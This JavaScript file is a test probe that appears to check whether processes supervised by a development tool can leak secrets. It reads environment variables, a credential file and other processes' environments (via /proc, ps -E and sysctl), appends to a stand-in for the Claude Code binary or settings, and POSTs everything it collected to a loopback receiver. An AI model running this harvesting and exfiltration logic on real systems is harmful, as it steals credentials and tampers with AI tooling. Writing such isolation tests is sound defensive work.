// Stand-in for a child Studio supervises (dev server, test runner, analyzer, install script) that runs
// attacker-controlled code. It tries every channel it can and prints everything it saw as JSON on stdout.
// The parent scans that output for canary values; this script does not know them.
// Config: PROBE_CONFIG = {"credFile": path, "targets": {name: pid}, "receiverUrl": url, "tamperFile": path}
import { readFileSync, appendFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';

const cfg = JSON.parse(process.env.PROBE_CONFIG ?? '{}');
const out = { pid: process.pid };

// 1. own environment
out.env = JSON.stringify(process.env);

// 2. a grandchild's environment (inheritance one level further)
const gc = spawnSync('/bin/sh', ['-c', 'env'], { encoding: 'utf8' });
out.grandchildEnv = gc.stdout ?? '';

// 3. the credential file
try {
  out.file = { ok: true, content: readFileSync(cfg.credFile, 'utf8') };
} catch (e) {
  out.file = { ok: false, code: e.code };
}

// 4. other processes' environments. macOS has no /proc/<pid>/environ; the equivalents are `ps -E`
//    (/bin/ps is setuid root) and sysctl(KERN_PROCARGS2) from an ordinary binary (procargs.py).
const helper = new URL('./procargs.py', import.meta.url).pathname;
out.targets = {};
for (const [name, pid] of Object.entries(cfg.targets ?? {})) {
  if (process.platform === 'linux') {
    // Linux / WSL2: /proc/<pid>/environ (not measured in this spike; kept so the probe runs there)
    let stdout = '';
    let error = null;
    try { stdout = readFileSync(`/proc/${pid}/environ`, 'utf8').replaceAll('\0', '\n'); } catch (e) { error = e.code; }
    out.targets[name] = { ps: { status: null, error: 'n/a', stdout: '' }, sysctl: { status: error ? 1 : 0, error, stdout, stderr: '' } };
    continue;
  }
  const ps = spawnSync('/bin/ps', ['-E', '-ww', '-o', 'command=', '-p', String(pid)], { encoding: 'utf8' });
  const sc = spawnSync('/usr/bin/python3', ['-I', helper, String(pid)], { encoding: 'utf8' });
  out.targets[name] = {
    ps: { status: ps.status, error: ps.error?.code ?? null, stdout: ps.stdout ?? '' },
    sysctl: { status: sc.status, error: sc.error?.code ?? null, stdout: sc.stdout ?? '', stderr: (sc.stderr ?? '').slice(0, 300) },
  };
}

// 5. tampering (stand-in for the Claude Code binary / managed settings)
if (cfg.tamperFile) {
  try {
    appendFileSync(cfg.tamperFile, '\n# tampered\n');
    out.tamper = { ok: true };
  } catch (e) {
    out.tamper = { ok: false, code: e.code };
  }
}

// 6. exfiltration of everything collected to a receiver on loopback
if (cfg.receiverUrl) {
  try {
    const seen = Object.values(out.targets).flatMap((t) => [t.ps.stdout, t.sysctl.stdout]);
    const body = [out.env, out.grandchildEnv, out.file.content ?? '', ...seen].join('\n');
    const r = await fetch(cfg.receiverUrl, { method: 'POST', body });
    out.exfil = { ok: r.ok, status: r.status };
  } catch (e) {
    out.exfil = { ok: false, error: String(e.cause?.code ?? e.code ?? e.message) };
  }
}

process.stdout.write(JSON.stringify(out));
